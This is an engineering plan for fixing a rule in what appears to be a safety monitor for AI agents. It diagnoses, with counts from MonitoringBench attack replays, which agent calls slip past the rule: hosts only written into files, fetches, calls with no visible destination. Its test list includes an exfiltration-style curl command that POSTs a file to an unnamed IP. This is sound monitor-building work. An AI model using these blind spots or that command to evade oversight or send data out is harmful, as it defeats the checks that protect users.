# host-not-in-request: diagnosis and fix plan (6 Dec 2026, written before any code)

Branch `host-rule-fix` from `secret-file` (21f4776). Owner decision (6 Dec, ~17:35): "Yes, diagnose and fix
(Recommended)": find why `CHANNEL-PROVENANCE:host-not-in-request` almost never fires, fix it from its own source
(CaMeL: the recipient should come from the person), measure once; it asks, never blocks; then freeze.

## 1. Diagnosis (frozen secret-file code, counts only, practice half through the guarded loader)

Method: the measured replay (map ON coordinator, `evaluation.monitoringbench.run._coordinator(True)`, same event
order as `evaluation.hills.run.feed`) of every practice attack unit holding an attack-target call that ended at
ALLOW (408 calls, 322 units), and of the honest units of a fixed-seed sample (seed 20261206) of 300 honest ALLOW
calls. CHANNEL's `check` was wrapped to record, for the chosen calls, each gate of `channel_send.host_not_in_request`
from CHANNEL's own fact output (`cd`, `fm`, `map_read`). Script and counts (private, outside git):
`kavach-data/runs/host-rule-diag/` (`host_diag.py`, `analyse.py`, `diag-counts.json`).

Gates, in code order (attack-target ALLOW calls: bash 232, text_editor 165, python 11; honest sample 300):

| Gate | Attack-target calls | Honest sample |
|---|---|---|
| map gave no reading ("only while the map read the call") | 0 | 0 |
| no first message | 0 | 0 |
| no outbound connection read | **408** (bash 232, text_editor 165, python 11) | 300 |
| host named in the first message | 0 | 0 |

The map gate and the first-message gate stop nothing here: the map read every examined call and every unit has a
first message (the replay sends the task as the root's first UserPromptSubmit). Every one of the 408 calls stops at
"no outbound connection". Why (first matching reason; same for the target IP's own place):

| Why no outbound connection | bash | text_editor | python | all | honest sample |
|---|---|---|---|---|---|
| no destination read at all (an `echo`, a config edit, `iptables`, a Python program) | 101 | 41 | 7 | 149 | 261 |
| a URL only written into a file (create / str_replace / here-document) | 22 | 83 | 2 | 107 | 12 |
| a bare address only written into a file (CHANNEL's "unsure" whole value) | 12 | 41 | 2 | 55 | 4 |
| a fetch only (the shell reader: `fetches`, e.g. `curl` with no upload option) | 97 | 0 | 0 | 97 | 12 |
| loopback only | 0 | 0 | 0 | 0 | 11 |

Where the side task's target IP sits in the 408 calls: not a destination at all 176; a fetch (shell reader, in) 90;
a URL in written text 87; a bare address in written text 59. In 0 calls is it named in the first message.
Common shapes (by the shell reader's programs or the editor command): text_editor `create` of `.c`, `.py`, `.json`,
`.sh`, `.go` or extension-less files; `str_replace` in `.conf` / `.py`; bash `echo`, `cat` here-documents,
`curl` fetches, `python3 -c`.

**So the gap is mainly not a narrowing in the rule.** It is calls that only WRITE a host into a file or a script
that runs later (162 of 408), calls with no destination a reader can see (149), and fetches (97). Linking a written
script to its later run has no source and is out of scope (owner); it is not built.

**How the job-card checker read `host-not-named` differently** (branch job-card-test, `kavach/experimental/job_card.py`
at 611497b): it counts ANY host of the call's destinations (`channel_dest.read` without the map), in ANY direction,
INCLUDING URLs only written into a file (its plan section 2, KAVACH-CHOICE), against the card's hosts (the
`main_task_description` field, not the replay's first message). Re-running its unchanged checker on the same 20
tasks reproduces 57 attack calls in 46 runs; split by what the unnamed host is:

| job-card `host-not-named` attack calls | bash | text_editor | python | all |
|---|---|---|---|---|
| a URL only written into a file | 17 | 22 | 0 | 39 |
| a fetch (connection, inbound) | 16 | 0 | 2 | 18 |
| a send (outbound connection) | 0 | 0 | 0 | **0** |

None of its 57 is a send; its own `action-not-named:send` count on attacks is 0 too.

## 2. The fix, only what the rule's own sources support

Sources (on disk under kavach-data/standards/):
- CaMeL, papers/camel.txt: "send email policy: Recipients must come from the user"; "if all participants come from
  a trusted source (e.g., directly from the user), then data can be shared with them".
- ATT&CK v20.1 AN2080 (enterprise-attack.json): "an outbound connection from the same lineage to a destination
  outside $AuthorizedAIEndpoints$".

F1. **Remove the gate "only while the live map read the call".** Its origin (docs/host-not-in-request-plan.md,
4 Dec): "no reading of what the call contacts is available without the map". Since 6 Dec CHANNEL has its own one
destination reader (`channel_dest.read`, the map's reading merged in, the map only adds), so the reason no longer
holds, and neither source asks for it. With the map off, or when the map gives no reading, CHANNEL's own reader's
outbound hosts are used.

Kept as the sources and owner decisions say (no change):
- outbound connections only (AN2080 "outbound connection"); a host merely written into a file is NOT a connection
  (`reader != "written-text"`, and CHANNEL's "unsure" bare addresses never cause a verdict); no file text is turned
  into a connection;
- `filter_main_fetch` (registered X8; see section 5, decision D1, not changed here);
- loopback excluded (owner decision 5 Dec, registry `definition_loopback`, via `CallDestinations.outbound()`);
- hosts compared as whole values (`host_syntax.host_key` through `channel_dest.host_named`);
- first message = the root's first typed prompt only (`read_first_message(view.start)`); no first message, no ask;
- verdict ESCALATE, never BLOCK (owner); the rule runs only where CHANNEL would otherwise ALLOW (never lowers).

Code: `kavach/ministers/channel_send.py` `host_not_in_request(cd, fm)` (the `map_read` argument removed, docstring
quotes the sources and the filters); `kavach/ministers/channel.py` caller. Registry entry: `asserts`, checklist
`4_logic` and `6_blind_spots_and_evasion`, tests, and a `history.host_rule_fix_2026_12_06` record.

## 3. Tests (new file tests/test_host_rule_fix.py; every case map on AND map off; RFC 5737 addresses)

- attack-like connection to an unnamed IP (`curl -X POST --data-binary @file http://203.0.113.7:8080/u`): ask;
- twin: the same host named in the first message: no ask from this rule;
- the host named only in a LATER prompt: still asked (first message only);
- loopback (`127.0.0.1`): nothing from this rule;
- a write of text containing the host (a Write of a Python file, a bash here-document): nothing from this rule;
- a fetch: nothing from this rule (filter kept);
- no first message: no ask; and the verdict is ESCALATE, never BLOCK.
`tests/test_host_not_in_request.py::test_the_map_off_no_ask` is renamed for what it now shows (a fetch, map off).
Full suite once; new failures reported apart from those already failing on 21f4776.

## 4. Expected effect and the measurement

Expected on MonitoringBench practice: close to no change, because the map read every examined call. Measured once:
frozen copy of the fix commit, detached, 2 workers, load gate 150, name `host-rule-mb`; compared with
`secret-file-mb` (honest calls and units, attack-target and other attack calls, BLOCK and ESCALATE apart, Wilson
intervals, every changed attack-target row). The point of the run is to show the change is what the plan says
(asks only where the map gave no reading) and to count any honest calls and units that gain an ask.

## 5. Not done here (reported, not built)

- D1 (a decision for the owner, not taken here): whether a FETCH is an "outbound connection". AN2080's words are
  network-direction words ("an outbound connection ... to a destination"), and CaMeL itself names "a tool that sends
  emails or that requests a web page" as a place data must not flow to; the registered X8 filter reads CaMeL's
  "recipients" as data direction and drops fetch-only hosts. Size if the filter were dropped (from section 1, upper
  bounds): attack-target ALLOW calls with a fetch to an unnamed host 97 (bash; the target IP is the fetched host in
  90); honest sample 12 of 300 fetch-only calls (whether named not counted).
- Written script run later: no source; out of scope.
- The `python` tool's code: CHANNEL's reader records "text to run that no reader reads" (7 target calls); the Python
  reader is not CHANNEL's destination reader; not changed here (not my file).
- `echo` / config edits naming a host: not a connection by any reader; nothing to fix in this rule.

## 6. What could go wrong; stop rules

- Map-off or unmapped honest calls gain asks: reported as counted, not tuned.
- A test elsewhere expects "map off: no ask": fixed only if it tests this rule's gate; otherwise reported.
- Stop if the full suite shows a new failure outside this rule's tests; stop if the run shows any BLOCK change
  (this fix can only add ESCALATE); never touch sealed data, `main`, or the tag.
